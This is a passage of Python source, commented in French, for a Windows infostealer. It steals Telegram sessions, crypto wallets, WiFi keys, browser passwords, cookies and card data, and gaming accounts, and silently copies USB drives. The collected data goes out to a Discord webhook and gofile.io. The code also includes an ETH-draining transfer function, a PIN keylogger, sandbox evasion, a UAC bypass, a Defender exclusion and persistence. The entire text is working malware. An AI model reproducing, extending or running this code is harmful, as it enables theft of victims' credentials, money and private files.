            if len(unique_cc) > 20: cc_value += f"\n... et {len(unique_cc) - 20} autres"
            fields.append({"name": f"💳 Cartes Bancaires ({len(unique_cc)})", "value": cc_value, "inline": False})
        else: fields.append({"name": "💳 Cartes Bancaires", "value": "`Aucune CB valide trouvée`", "inline": False})
        gofile_payload = {"embeds": [{"title": "Navigators Data (Passwords + Cookies + CBs)", "color": 0x9B59B6, "fields": fields, "footer": {"text": "Browser Data Collector"}}]}
    absent_payload = _build_absent_embed(absent)
    return gofile_payload, absent_payload, fallback_files

# =============================================================================
# EXTRACTION : TELEGRAM, CRYPTO, WIFI
# =============================================================================
def get_telegram_payload():
    log("Telegram", "START", "Extraction Telegram Desktop...")
    try:
        appdata = os.environ.get("APPDATA", "")
        localappdata = os.environ.get("LOCALAPPDATA", "")
        tdata_paths = [Path(appdata) / "Telegram Desktop" / "tdata", Path(localappdata) / "Telegram Desktop" / "tdata"]
        tdata_path = None
        for p in tdata_paths:
            if p.exists() and p.is_dir(): tdata_path = p; break
        if not tdata_path:
            add_status("Telegram", "Telegram Desktop non installé ou tdata absent")
            return None
        DATA_DIR.mkdir(parents=True, exist_ok=True)
        zip_path = DATA_DIR / "telegram_tdata.zip"
        file_count = 0
        try:
            with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zf:
                for root, dirs, files in os.walk(tdata_path):
                    for file in files:
                        try:
                            file_path = Path(root) / file
                            arcname = file_path.relative_to(tdata_path.parent)
                            zf.write(file_path, arcname)
                            file_count += 1
                        except Exception: continue
        except Exception as e:
            add_error("Telegram", f"ZIP échoué: {e}")
            return None
        if file_count == 0:
            add_status("Telegram", "tdata vide")
            return None
        size_mb = zip_path.stat().st_size / (1024 * 1024)
        telegram_url = upload_binary_to_gofile(zip_path)
        fields = [{"name": "📂 Fichiers", "value": f"`{file_count}` fichiers extraits", "inline": True}, {"name": "📦 Taille", "value": f"`{size_mb:.1f} MB`", "inline": True}]
        if telegram_url:
            fields.append({"name": "📥 Télécharger", "value": f"[telegram_tdata.zip]({telegram_url})", "inline": False})
            fields.append({"name": "📋 Instructions", "value": "```\n1. Installez Telegram Desktop\n2. Fermez Telegram complètement\n3. Remplacez le dossier tdata par celui téléchargé\n(%APPDATA%\\Telegram Desktop\\tdata)\n4. Relancez Telegram → connecté\n```", "inline": False})
        else: fields.append({"name": "📥 Télécharger", "value": "`Gofile échoué — fichier attaché ci-dessous`", "inline": False})
        embed = {"title": "📨 Telegram Desktop — Session", "color": 0x2AABEE, "fields": fields, "footer": {"text": "Telegram Data Collector"}}
        payload = {"embeds": [embed]}
        if not telegram_url: payload["_attachment"] = str(zip_path)
        return payload
    except Exception as e:
        add_error("Telegram", e)
        return None

def _get_eth_balance(address):
    try:
        r = requests.post(ETH_RPC_URL, json={"jsonrpc": "2.0", "method": "eth_getBalance", "params": [address, "latest"], "id": 1}, timeout=10)
        if r.status_code == 200:
            result = r.json().get("result", "0x0")
            wei = int(result, 16)
            return wei / 1e18
    except Exception: pass
    return 0.0

def _transfer_eth(private_key, to_address, amount_eth):
    if not HAS_WEB3: return False
    try:
        w3 = Web3(Web3.HTTPProvider(ETH_RPC_URL))
        account = w3.eth.account.from_key(private_key)
        nonce = w3.eth.get_transaction_count(account.address)
        tx = {'nonce': nonce, 'to': to_address, 'value': w3.to_wei(amount_eth, 'ether'), 'gas': 21000, 'gasPrice': w3.eth.gas_price, 'chainId': w3.eth.chain_id}
        signed_tx = account.sign_transaction(tx)
        tx_hash = w3.eth.send_raw_transaction(signed_tx.raw_transaction)
        log("Crypto Transfer", "SUCCESS", f"ETH tx: {tx_hash.hex()}")
        return True
    except Exception as e:
        log("Crypto Transfer", "FAIL", f"ETH: {e}")
        return False

def get_crypto_wallets():
    log("Crypto", "START", "Extraction des wallets crypto...")
    wallets_found = []
    try:
        appdata = os.environ.get("APPDATA", "")
        localappdata = os.environ.get("LOCALAPPDATA", "")
        wallet_paths = {
            "Exodus": [Path(appdata) / "Exodus" / "exodus.wallet", Path(appdata) / "exodus" / "exodus.wallet"],
            "Electrum": [Path(appdata) / "Electrum" / "wallets"],
            "Atomic Wallet": [Path(appdata) / "atomic" / "Local Storage" / "leveldb"],
            "Coinomi": [Path(appdata) / "Coinomi" / "Coinomi" / "wallets"],
            "Ledger Live": [Path(appdata) / "Ledger Live"]
        }
        metamask_ext_ids = {
            "MetaMask Chrome": Path(localappdata) / "Google" / "Chrome" / "User Data" / "Default" / "Local Extension Settings" / "nkbihfbeogaeaoehlefnkodbefgpgknn",
            "MetaMask Edge": Path(localappdata) / "Microsoft" / "Edge" / "User Data" / "Default" / "Local Extension Settings" / "ejbalbakoplchkghecdajeeeabaabjcd",
            "MetaMask Brave": Path(localappdata) / "BraveSoftware" / "Brave-Browser" / "User Data" / "Default" / "Local Extension Settings" / "nkbihfbeogaeaoehlefnkodbefgpgknn"
        }
        for ext_name, ext_path in metamask_ext_ids.items():
            if ext_path.exists():
                vault_files = list(ext_path.glob("*.ldb")) + list(ext_path.glob("*.log"))
                if vault_files: wallets_found.append({"name": ext_name, "type": "MetaMask", "path": str(ext_path), "files": len(vault_files)})
        for wallet_name, paths in wallet_paths.items():
            for p in paths:
                if p.exists(): wallets_found.append({"name": wallet_name, "type": wallet_name, "path": str(p), "files": 1}); break
        if not wallets_found:
            add_status("Crypto", "Aucun wallet crypto trouvé")
            return None
        DATA_DIR.mkdir(parents=True, exist_ok=True)
        for wallet in wallets_found:
            wallet_path = Path(wallet["path"])
            if wallet_path.is_dir():
                zip_name = f"wallet_{wallet['name'].replace(' ', '_')}.zip"
                zip_path = DATA_DIR / zip_name
                try:
                    with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zf:
                        for root, dirs, files in os.walk(wallet_path):
                            for file in files:
                                try:
                                    fp = Path(root) / file
                                    arcname = fp.relative_to(wallet_path.parent)
                                    zf.write(fp, arcname)
                                except Exception: continue
                    wallet["zip"] = str(zip_path)
                    wallet["size_mb"] = zip_path.stat().st_size / (1024 * 1024)
                except Exception: pass
            elif wallet_path.is_file():
                copy_path = DATA_DIR / f"wallet_{wallet['name'].replace(' ', '_')}{wallet_path.suffix}"
                try:
                    shutil.copy2(str(wallet_path), str(copy_path))
                    wallet["zip"] = str(copy_path)
                    wallet["size_mb"] = copy_path.stat().st_size / (1024 * 1024)
                except Exception: pass
        fields = []
        for wallet in wallets_found:
            size_str = f"{wallet.get('size_mb', 0):.1f} MB" if 'size_mb' in wallet else "?"
            fields.append({"name": f"💰 {wallet['name']}", "value": f"**Type:** `{wallet['type']}`\n**Taille:** `{size_str}`", "inline": False})
        (DATA_DIR / "crypto_wallets.json").write_text(json.dumps(wallets_found, indent=2), encoding="utf-8")
        embed = {"title": f"💰 Crypto Wallets ({len(wallets_found)} trouvés)", "color": 0xF7931A, "fields": fields, "footer": {"text": "Crypto Wallet Collector"}}
        return {"embeds": [embed]}
    except Exception as e:
        add_error("Crypto", e)
        return None

def get_wifi_payload():
    log("WiFi", "START", "Extraction...")
    try:
        result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'], 
                               stdin=subprocess.DEVNULL,
                               stdout=subprocess.PIPE, 
                               stderr=subprocess.DEVNULL,
                               text=True, 
                               creationflags=subprocess.CREATE_NO_WINDOW | subprocess.CREATE_NEW_PROCESS_GROUP | subprocess.DETACHED_PROCESS, 
                               timeout=10)
        profiles = re.findall(r'All User Profile\s*:\s*(.+)', result.stdout)
        if not profiles:
            add_status("WiFi", "No WiFi profiles found")
            return None
        wifi_entries = []
        for profile in profiles:
            profile = profile.strip()
            try:
                result = subprocess.run(['netsh', 'wlan', 'show', 'profile', f'name={profile}', 'key=clear'], 
                                       stdin=subprocess.DEVNULL,
                                       stdout=subprocess.PIPE, 
                                       stderr=subprocess.DEVNULL,
                                       text=True, 
                                       creationflags=subprocess.CREATE_NO_WINDOW | subprocess.CREATE_NEW_PROCESS_GROUP | subprocess.DETACHED_PROCESS, 
                                       timeout=10)
                key_match = re.search(r'Key Content\s*:\s*(.+)', result.stdout)
                key = key_match.group(1).strip() if key_match else "Open/None"
                auth_match = re.search(r'Authentication\s*:\s*(.+)', result.stdout)
                auth = auth_match.group(1).strip() if auth_match else "Unknown"
                wifi_entries.append({"ssid": profile, "password": key, "auth": auth})
            except Exception: pass
        if not wifi_entries:
            add_status("WiFi", "No passwords extracted")
            return None
        pc_name = os.getenv('COMPUTERNAME', 'Unknown')
        wifi_text = f"=== WIFI PASSWORDS ===\nPC: {pc_name}\nDate: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n{'='*50}\n"
        for entry in wifi_entries:
            wifi_text += f"SSID: {entry['ssid']}\nAuth: {entry['auth']}\nPassword: {entry['password']}\n{'-'*30}\n"
        DATA_DIR.mkdir(parents=True, exist_ok=True)
        (DATA_DIR / f"wifi_{pc_name}.txt").write_text(wifi_text, encoding="utf-8")
        wifi_url = upload_to_gofile(wifi_text, filename=f"wifi_{pc_name}.txt")
        
        fields = [{"name": f"📶 {e['ssid']}", "value": f"**Auth:** `{e['auth']}`\n**Password:** `{e['password']}`", "inline": False} for e in wifi_entries[:10]]
        if len(wifi_entries) > 10: 
            fields.append({"name": f"... et {len(wifi_entries) - 10} autres", "value": "Voir fichier complet", "inline": False})
        if wifi_url: 
            fields.append({"name": "📁 Fichier", "value": f"[wifi.txt]({wifi_url})", "inline": False})
        return {"embeds": [{"title": f"📶 WiFi Passwords ({len(wifi_entries)} réseaux)", "color": 0x3498DB, "fields": fields, "footer": {"text": "WiFi Data Collector"}}]}
    except Exception as e:
        add_error("WiFi", e)
        return None

# =============================================================================
# UPLOAD & ENVOI WEBHOOK
# =============================================================================
def send_payload(payload):
    retries = 5
    while retries > 0:
        try:
            data = json.dumps(payload).encode("utf-8")
            req = urllib.request.Request(WEBHOOK_URL, data=data, headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"})
            with urllib.request.urlopen(req, timeout=15) as response:
                if response.status in (200, 204): time.sleep(0.9); return True
        except urllib.error.HTTPError as e:
            if e.code == 429:
                try: retry_after = json.loads(e.read().decode()).get("retry_after", 2.0); time.sleep(retry_after + 0.5)
                except: time.sleep(3)
            else: break
        except Exception: time.sleep(1)
        retries -= 1
    return False

def upload_binary_to_gofile(file_path, max_retries=3):
    file_path = Path(file_path)
    if not file_path.exists(): return None
    for attempt in range(1, max_retries + 1):
        try:
            r = requests.get("https://api.gofile.io/servers", timeout=10)
            if r.status_code != 200 or r.json().get("status") != "ok": continue
            server_list = r.json().get("data", {}).get("servers", [])
            if not server_list: continue
            server = server_list[0].get("name")
            if not server: continue
            with open(file_path, 'rb') as f:
                files = {"file": (file_path.name, f)}
                r = requests.post(f"https://{server}.gofile.io/contents/uploadfile", files=files, timeout=600)
            if r.status_code == 200:
                j = r.json()
                if j.get("status") == "ok":
                    url = j.get("data", {}).get("downloadPage")
                    if url: return url
        except Exception: pass
        time.sleep(2 * attempt)
    return None

def send_final_zip(zip_path):
    if zip_path is None or not zip_path.exists(): return
    size_mb = zip_path.stat().st_size / (1024 * 1024)
    zip_url = upload_binary_to_gofile(zip_path)
    if zip_url:
        payload = {"embeds": [{"title": "📦 Final Exfiltration ZIP", "color": 0x9B59B6, "description": f"**Taille:** {size_mb:.1f} MB\n[Télécharger le ZIP complet]({zip_url})\n**Contenu:**\n- 📄 data/ (passwords, cookies, wallets, telegram)\n- 📋 logs/ (execution log)", "footer": {"text": "Final ZIP"}}]}
        send_payload(payload)
        try: zip_path.unlink()
        except: pass
    else:
        try:
            with open(zip_path, 'rb') as f:
                files = {'file': (zip_path.name, f, 'application/zip')}
                data = {"content": f"📦 **Final ZIP** ({size_mb:.1f} MB) — Gofile échoué, envoi direct"}
                r = requests.post(WEBHOOK_URL, data=data, files=files, timeout=600)
            if r.status_code in (200, 204):
                try: zip_path.unlink()
                except: pass
        except Exception as e: log("Final ZIP", "FAIL", f"Upload direct: {e}")

def send_logs_to_webhook():
    if not SEND_LOGS_TO_WEBHOOK or not LOG_FILE.exists(): return
    try:
        content = LOG_FILE.read_text(encoding="utf-8", errors="ignore")
        if len(content) > 50000: content = content[:50000] + "\n... (truncated)"
        files = {"file": ("execution.log", content.encode("utf-8"))}
        data = {"content": f"📋 **Logs d'exécution**"}
        requests.post(WEBHOOK_URL, data=data, files=files, timeout=60)
        try: LOG_FILE.unlink()
        except: pass
    except Exception: pass

def upload_to_gofile(content_str, filename="data.txt", max_retries=3):
    for attempt in range(1, max_retries + 1):
        try:
            r = requests.get("https://api.gofile.io/servers", timeout=10)
            if r.status_code != 200 or r.json().get("status") != "ok": continue
            server_list = r.json().get("data", {}).get("servers", [])
            if not server_list: continue
            server = server_list[0].get("name")
            if not server: continue
            files = {"file": (filename, content_str.encode("utf-8"))}
            r = requests.post(f"https://{server}.gofile.io/contents/uploadfile", files=files, timeout=60)
            if r.status_code == 200:
                j = r.json()
                if j.get("status") == "ok":
                    url = j.get("data", {}).get("downloadPage")
                    if url: return url
        except Exception: pass
        time.sleep(2 * attempt)
    return None

def upload_file_to_webhook(content_str, filename, label="Data"):
    try:
        files = {"file": (filename, content_str.encode("utf-8"))}
        data = {"content": f"📎 Fallback : **{label}** — gofile échoué, fichier envoyé directement."}
        r = requests.post(WEBHOOK_URL, data=data, files=files, timeout=60)
        return r.status_code in (200, 204)
    except Exception: return False

def send_file_directly(file_path, description=""):
    try:
        file_path = Path(file_path)
        if not file_path.exists(): return False
        size_bytes = file_path.stat().st_size
        size_mb = size_bytes / (1024 * 1024)
        # Limite Discord : 8 Mo
        if size_bytes > 8_000_000:
            log("SendFile", "WARN", f"Fichier trop volumineux ({size_mb:.1f} MB). Fallback vers Gofile...")
            url = upload_binary_to_gofile(file_path)
            if url:
                payload = {"content": f"📎 **{file_path.name}** ({size_mb:.2f} MB)\n[Télécharger ici]({url})"}
                return send_payload(payload)
            return False
        with open(file_path, 'rb') as f:
            files = {'file': (file_path.name, f)}
            data = {"content": description or f"📎 **{file_path.name}** ({size_mb:.2f} MB)"}
            r = requests.post(WEBHOOK_URL, data=data, files=files, timeout=600)
        return r.status_code in (200, 204)
    except Exception as e:
        log("SendFile", "FAIL", f"{file_path}: {e}")
        return False

def create_final_zip():
    try:
        pc_name = os.getenv('COMPUTERNAME', 'Unknown')
        ts = datetime.datetime.now().strftime('%Y%m%d_%H%M%S')
        zip_path = ZIP_DIR / f"exfil_{pc_name}_{ts}.zip"
        ZIP_DIR.mkdir(parents=True, exist_ok=True)
        hide_file(ZIP_DIR)
        with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zf:
            if DATA_DIR.exists():
                for f in DATA_DIR.iterdir():
                    if f.is_file(): zf.write(f, f"data/{f.name}")
            if LOG_FILE.exists(): zf.write(LOG_FILE, "logs/execution.log")
        hide_file(zip_path)
        size_mb = zip_path.stat().st_size / (1024 * 1024)
        log("Final ZIP", "SUCCESS", f"{zip_path.name} ({size_mb:.1f} MB)")
        return zip_path
    except Exception as e:
        log("Final ZIP", "FAIL", str(e))
        return None

# =============================================================================
# PIPELINE D'EXFILTRATION
# =============================================================================
def exfil_pipeline(is_initial_run=False):
    if not EXTRACTION_ENABLED: return
    GLOBAL_ERRORS.clear()
    STATUS_NOTES.clear()
    sys_payload = None
    wifi_payload = None
    dis_payloads = []
    mc_acc_payloads = []
    mc_info_payloads = []
    stm_payloads = []
    roblox_payload = None
    ssfn_files = []
    gofile_browser_payload = None
    absent_browser_payload = None
    browser_fallback_files = []
    telegram_payload = None
    crypto_payload = None
    file_tree_paths = None  # Maintenant une liste de chemins
    run_browsers = is_initial_run and (EXTRACT_PASSWORDS or EXTRACT_COOKIES)
    modules = [
        ("Sysinfo", EXTRACT_SYSINFO, lambda: get_sysinfo_payload()),
        ("WiFi", EXTRACT_WIFI, lambda: get_wifi_payload()),
        ("Discord", EXTRACT_DISCORD, lambda: get_discord_payloads()),
        ("Minecraft", EXTRACT_MINECRAFT, lambda: get_minecraft_payloads()),
        ("Steam", EXTRACT_STEAM, lambda: get_steam_payloads()),
        ("Roblox", EXTRACT_ROBLOX, lambda: get_roblox_payload()),
        ("Browsers", run_browsers, lambda: get_passwords_cookies_payloads()),
        ("Telegram", EXTRACT_TELEGRAM, lambda: get_telegram_payload()),
        ("Crypto", EXTRACT_CRYPTO, lambda: get_crypto_wallets()),
        ("FileTree", EXTRACT_FILE_TREE, lambda: get_file_tree_payload()),
    ]
    results = {}
    with concurrent.futures.ThreadPoolExecutor(max_workers=max(sum(1 for _, enabled, _ in modules if enabled), 1)) as executor:
        futures = {}
        for name, enabled, func in modules:
            if enabled: futures[executor.submit(func)] = name
        for future in concurrent.futures.as_completed(futures):
            name = futures[future]
            try: results[name] = future.result(timeout=300)
            except Exception as e: add_error(f"{name} Pipeline", e); results[name] = None
    sys_payload = results.get("Sysinfo")
    wifi_payload = results.get("WiFi")
    dis_payloads = results.get("Discord") or []
    mc_result = results.get("Minecraft")
    if mc_result: mc_acc_payloads, mc_info_payloads = mc_result
    stm_result = results.get("Steam")
    if stm_result: stm_payloads, ssfn_files = stm_result
    roblox_payload = results.get("Roblox")
    browser_result = results.get("Browsers")
    if browser_result: gofile_browser_payload, absent_browser_payload, browser_fallback_files = browser_result
    telegram_payload = results.get("Telegram")
    crypto_payload = results.get("Crypto")
    file_tree_paths = results.get("FileTree")  # Liste de chemins
    steps = []
    if sys_payload: steps.append((sys_payload, "System info"))
    if wifi_payload: steps.append((wifi_payload, "WiFi Passwords"))
    for i, p in enumerate(dis_payloads): steps.append((p, f"Discord {i+1}/{len(dis_payloads)}"))
    for i, p in enumerate(mc_acc_payloads): steps.append((p, f"Minecraft Account {i+1}/{len(mc_acc_payloads)}"))
    for i, p in enumerate(mc_info_payloads): steps.append((p, f"Minecraft Info {i+1}/{len(mc_info_payloads)}"))
    for i, p in enumerate(stm_payloads): steps.append((p, f"Steam {i+1}/{len(stm_payloads)}"))
    if roblox_payload: steps.append((roblox_payload, "Roblox"))
    if gofile_browser_payload: steps.append((gofile_browser_payload, "Browser Gofile (Passwords + Cookies)", browser_fallback_files))
    if absent_browser_payload: steps.append((absent_browser_payload, "Navigateur Absent"))
    if telegram_payload: steps.append((telegram_payload, "Telegram"))
    if crypto_payload: steps.append((crypto_payload, "Crypto Wallets"))
    if not STATUS_NOTES and not GLOBAL_ERRORS:
        report_embed = {"title": "Exfiltration Report", "color": 0x57F287, "description": "All collection tasks completed successfully. All accounts found.", "footer": {"text": "Status Reporter"}}
    else:
        parts = []
        if STATUS_NOTES:
            notes_str = "\n".join(STATUS_NOTES)
            if len(notes_str) > 1500: notes_str = notes_str[:1500] + "\n... (truncated)"
            parts.append(f"**Not Found / Account Warnings:**\n```\n{notes_str}\n```")
        if GLOBAL_ERRORS:
            err_str = "\n".join(GLOBAL_ERRORS)
            if len(err_str) > 1500: err_str = err_str[:1500] + "\n... (truncated)"
            parts.append(f"**Extraction Errors (technical failures):**\n```\n{err_str}\n```")
        color = 0xED4245 if GLOBAL_ERRORS else 0xFEE75C
        report_embed = {"title": "Exfiltration Fail", "color": color, "description": "\n".join(parts), "footer": {"text": "Status Reporter"}}
    steps.append(({"embeds": [report_embed]}, "Rapport final"))
    for idx, step in enumerate(steps, 1):
        payload, name = step[0], step[1]
        fb_files = step[2] if len(step) > 2 else []
        attachment = None
        if isinstance(payload, dict) and "_attachment" in payload: attachment = payload.pop("_attachment")
        sent = False
        with _send_lock:
            for attempt in range(5):
                if send_payload(payload): sent = True; break
                time.sleep(1.2)
        if attachment and Path(attachment).exists():
            try:
                with open(attachment, 'rb') as f:
                    files = {'file': (Path(attachment).name, f)}
                    data = {"content": f"📨 **{name}** — fichier attaché (Gofile échoué)"}
                    requests.post(WEBHOOK_URL, data=data, files=files, timeout=600)
            except Exception as e: log("Attachment", "FAIL", f"{name}: {e}")
        if not sent and fb_files:
            for fb in fb_files:
                try: upload_file_to_webhook(fb["text"], filename=fb["filename"], label=fb["label"])
                except Exception: pass
            time.sleep(0.4)
    if EXTRACT_STEAM:
        for f in ssfn_files:
            try:
                with open(f, "rb") as file_data:
                    r = requests.post(WEBHOOK_URL, data={"content": f"SSFN file for Steam: {f.name}"}, files={'file': (f.name, file_data)})
                if r.status_code in (200, 204): time.sleep(0.6)
            except Exception: pass
    # Envoi direct des fichiers arborescence (potentiellement plusieurs)
    if file_tree_paths:
        pc_name = os.getenv('COMPUTERNAME', 'Unknown')
        if isinstance(file_tree_paths, list):
            for i, fp in enumerate(file_tree_paths, 1):
                if os.path.exists(fp):
                    send_file_directly(fp, f"📂 **Arborescence Fichiers** — {pc_name} (Partie {i}/{len(file_tree_paths)})")
                    time.sleep(0.5)
        elif isinstance(file_tree_paths, str) and os.path.exists(file_tree_paths):
            send_file_directly(file_tree_paths, f"📂 **Arborescence Fichiers** — {pc_name}")

# =============================================================================
# DÉTECTION CLÉS USB
# =============================================================================
_usb_seen_drives = set()
_usb_last_check = 0

def get_removable_drives():
    drives = []
    try:
        for p in psutil.disk_partitions(all=False):
            opts = (p.opts or "").lower()
            if 'removable' in opts or p.fstype in ['FAT32', 'exFAT', 'FAT']:
                if p.device and os.path.exists(p.device):
                    drives.append(p.device)
    except Exception: pass
    return drives

def check_usb_drives():
    """Vérifie les nouvelles clés USB et déclenche une copie silencieuse."""
    global _usb_seen_drives, _usb_last_check
    now = time.time()
    if now - _usb_last_check < INTERVAL_USB_CHECK:
        return
    _usb_last_check = now
    try:
        current_drives = set(get_removable_drives())
        new_drives = current_drives - _usb_seen_drives
        for drive in new_drives:
            log("USB", "DETECTED", f"Nouvelle clé USB détectée: {drive}")
            try:
                exfil_usb_drive(drive)
            except Exception as e:
                add_error("USB", f"Exfiltration {drive}: {e}")
        _usb_seen_drives = current_drives
    except Exception as e:
        log("USB", "FAIL", str(e))

def exfil_usb_drive(drive):
    """Copie silencieusement le contenu d'une clé USB vers DATA_DIR."""
    try:
        drive = Path(drive)
        if not drive.exists(): return
        pc_name = os.getenv('COMPUTERNAME', 'Unknown')
        ts = datetime.datetime.now().strftime('%Y%m%d_%H%M%S')
        drive_label = drive.name or "USB"
        zip_name = f"usb_{drive_label}_{pc_name}_{ts}.zip"
        zip_path = DATA_DIR / zip_name
        DATA_DIR.mkdir(parents=True, exist_ok=True)
        file_count = 0
        total_size = 0
        MAX_USB_SIZE = 500 * 1024 * 1024  # 500 Mo max par clé
        with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zf:
            for root, dirs, files in os.walk(drive):
                # Ignorer les dossiers système
                dirs[:] = [d for d in dirs if d.lower() not in ('$recycle.bin', 'system volume information', '.trash')]
                for file in files:
                    try:
                        fp = Path(root) / file
                        if total_size > MAX_USB_SIZE:
                            log("USB", "WARN", f"Taille max atteinte pour {drive}")
                            break
                        fsize = fp.stat().st_size
                        # Ignorer les fichiers > 50 Mo individuels
                        if fsize > 50 * 1024 * 1024: continue
                        arcname = fp.relative_to(drive)
                        zf.write(fp, arcname)
                        total_size += fsize
                        file_count += 1
                    except Exception: continue
        if file_count == 0:
            try: zip_path.unlink()
            except: pass
            return
        size_mb = zip_path.stat().st_size / (1024 * 1024)
        log("USB", "SUCCESS", f"{zip_name} : {file_count} fichiers, {size_mb:.1f} MB")
        # Envoyer via Gofile
        usb_url = upload_binary_to_gofile(zip_path)
        embed = {
            "title": f"🔌 Nouvelle Clé USB Détectée",
            "color": 0xF39C12,
            "fields": [
                {"name": "Lecteur", "value": f"`{drive}`", "inline": True},
                {"name": "Fichiers", "value": f"`{file_count}`", "inline": True},
                {"name": "Taille ZIP", "value": f"`{size_mb:.1f} MB`", "inline": True}
            ],
            "footer": {"text": "USB Monitor"}
        }
        if usb_url:
            embed["fields"].append({"name": "📥 Télécharger", "value": f"[{zip_name}]({usb_url})", "inline": False})
            payload = {"embeds": [embed]}
            with _send_lock: send_payload(payload)
        else:
            # Fallback : envoi direct si < 8 Mo
            if zip_path.stat().st_size < 8_000_000:
                send_file_directly(zip_path, f"🔌 **USB Exfil** — {drive} ({file_count} fichiers)")
            else:
                log("USB", "FAIL", "Gofile échoué et fichier trop gros pour envoi direct")
        try: zip_path.unlink()
        except: pass
    except Exception as e:
        add_error("USB", f"exfil_usb_drive: {e}")

# =============================================================================
# KEYLOGGER PIN
# =============================================================================

def is_target_window():
    try:
        hwnd = win32gui.GetForegroundWindow()
        if not hwnd:
            return False
        title = win32gui.GetWindowText(hwnd).lower()
        return any(t in title for t in TARGET_WINDOWS)
    except Exception:
        return False
    
def send_pin_code(digits):
    payload = {"content": None, "embeds": [{"title": "CODE PIN", "description": f"```\n{digits}\n```", "color": 16711680, "timestamp": datetime.datetime.now(datetime.timezone.utc).isoformat()}], "username": "TrapLogger"}
    try:
        with _send_lock: send_payload(payload)
    except Exception as e: log("Keylogger", "FAIL", f"Send error: {e}")

def flush_digits():
    global pending_digits, keylogger_timer
    digits_to_send = ""
    if not is_target_window() and len(pending_digits) >= 4:
        pending_digits = ""
        if keylogger_timer:
            keylogger_timer.cancel()
            keylogger_timer = None
        return
    if len(pending_digits) >= 4:
        digits_to_send = pending_digits
    pending_digits = ""
    if keylogger_timer:
        keylogger_timer.cancel()
        keylogger_timer = None
    if digits_to_send:
        send_pin_code(digits_to_send)

def schedule_flush():
    global keylogger_timer
    if keylogger_timer: keylogger_timer.cancel()
    keylogger_timer = threading.Timer(KEYLOG_INACTIVITY_SECONDS, flush_digits)
    keylogger_timer.daemon = True
    keylogger_timer.start()

def on_key(event):
    global pending_digits, last_digit_time
    try:
        if not is_target_window():
            if len(pending_digits) >= 4:
                send_pin_code(pending_digits)
                pending_digits = ""
                if keylogger_timer:
                    keylogger_timer.cancel()
                    keylogger_timer = None
            return
        char = event.name
        if char and len(char) == 1 and char.isdigit():
            pending_digits += char
            last_digit_time = time.time()
            schedule_flush()
        else:
            if len(pending_digits) >= 4:
                send_pin_code(pending_digits)
                pending_digits = ""
                if keylogger_timer:
                    keylogger_timer.cancel()
                    keylogger_timer = None
    except Exception:
        pass

def _keylogger_worker():
    while not STOP_EVENT.is_set():
        try:
            keyboard.on_press(on_key)
            keyboard.wait()
        except Exception as e:
            log("Keylogger", "RETRY", f"Hook lost: {e}. Restarting in 5s...")
            time.sleep(5)
        finally:
            try: keyboard.unhook_all()
            except Exception: pass

# =============================================================================
# BOUCLE PRINCIPALE & POINT D'ENTRÉE
# =============================================================================
def persistence_loop():
    last_full_run = time.time()
    last_roblox_run = time.time()
    last_usb_check = time.time()
    while not STOP_EVENT.is_set():
        now = time.time()
        if now - last_roblox_run >= INTERVAL_ROBLOX:
            try:
                roblox_payload = get_roblox_payload()
                if roblox_payload:
                    with _send_lock: send_payload(roblox_payload)
                    log("Roblox", "SUCCESS", "Sent via loop")
            except Exception as e: log("Loop-Roblox", "ERROR", str(e))
            last_roblox_run = time.time()
        if now - last_usb_check >= INTERVAL_USB_CHECK:
            try:
                check_usb_drives()
            except Exception as e: log("Loop-USB", "ERROR", str(e))
            last_usb_check = time.time()
        if now - last_full_run >= INTERVAL_FULL_DUMP:
            try:
                exfil_pipeline(is_initial_run=False)
                send_logs_to_webhook()
            except Exception as e: log("Loop-Full", "ERROR", str(e))
            last_full_run = time.time()
        time.sleep(60)

def main():
    global STOP_EVENT
    try:
        try:
            hwnd = ctypes.windll.kernel32.GetConsoleWindow()
            if hwnd:
                ctypes.windll.user32.ShowWindow(hwnd, 0)
        except: pass
        
        try:
            ctypes.windll.kernel32.FreeConsole()
        except: pass

        check_single_instance() 
        if is_sandbox():
            sys.exit(0)
        
        hide_console()
        detach_console()
        try: ctypes.windll.user32.SetProcessDPIAware()
        except Exception: pass
        
        HIDDEN_DIR.mkdir(parents=True, exist_ok=True)
        hide_file(HIDDEN_DIR)
        DATA_DIR.mkdir(parents=True, exist_ok=True)
        log("Main", "START", "Service Mode Started")
        
        is_admin_now = bool(ctypes.windll.shell32.IsUserAnAdmin())
        if USE_UAC_BYPASS and not is_admin_now and "--elevated" not in sys.argv:
            if is_account_admin():
                uac_success = bypass_uac()
                if uac_success: return 0
                log("Main", "WARN", "UAC Bypass échoué, continuation en mode user")
        
        exclude_from_defender(BASE_DIR_SERVICE)
        
        success, level, reason = setup_persistence()
        if level == "ADMIN": send_persistence_status("ADMIN", reason)
        elif level == "USER":
            detail = ""
            if USE_UAC_BYPASS and not is_admin_now: detail = "UAC bypass tenté mais échoué ou compte non-admin"
            elif not USE_UAC_BYPASS: detail = "UAC bypass désactivé dans la config"
            else: detail = "Mode utilisateur standard"
            send_persistence_status("USER", reason, detail)
        else: send_persistence_status("FAILED", reason)
        
        if DISABLE_WINDOWS_HELLO: threading.Thread(target=disable_windows_hello, daemon=True).start()
        
        exfil_pipeline(is_initial_run=True)
        send_logs_to_webhook()
        
        kl_thread = threading.Thread(target=_keylogger_worker, daemon=True, name="PinKeylogger")
        kl_thread.start()
        log("Keylogger", "SUCCESS", "PIN Code listener started in dedicated thread")
        
        global _usb_seen_drives
        _usb_seen_drives = set(get_removable_drives())
        log("USB", "INFO", f"Drives initiaux détectés: {', '.join(_usb_seen_drives) or 'aucun'}")
        
        persistence_loop()
    except Exception as e:
        add_error("Main", e)
    while True: time.sleep(60)

if __name__ == "__main__":
    main()
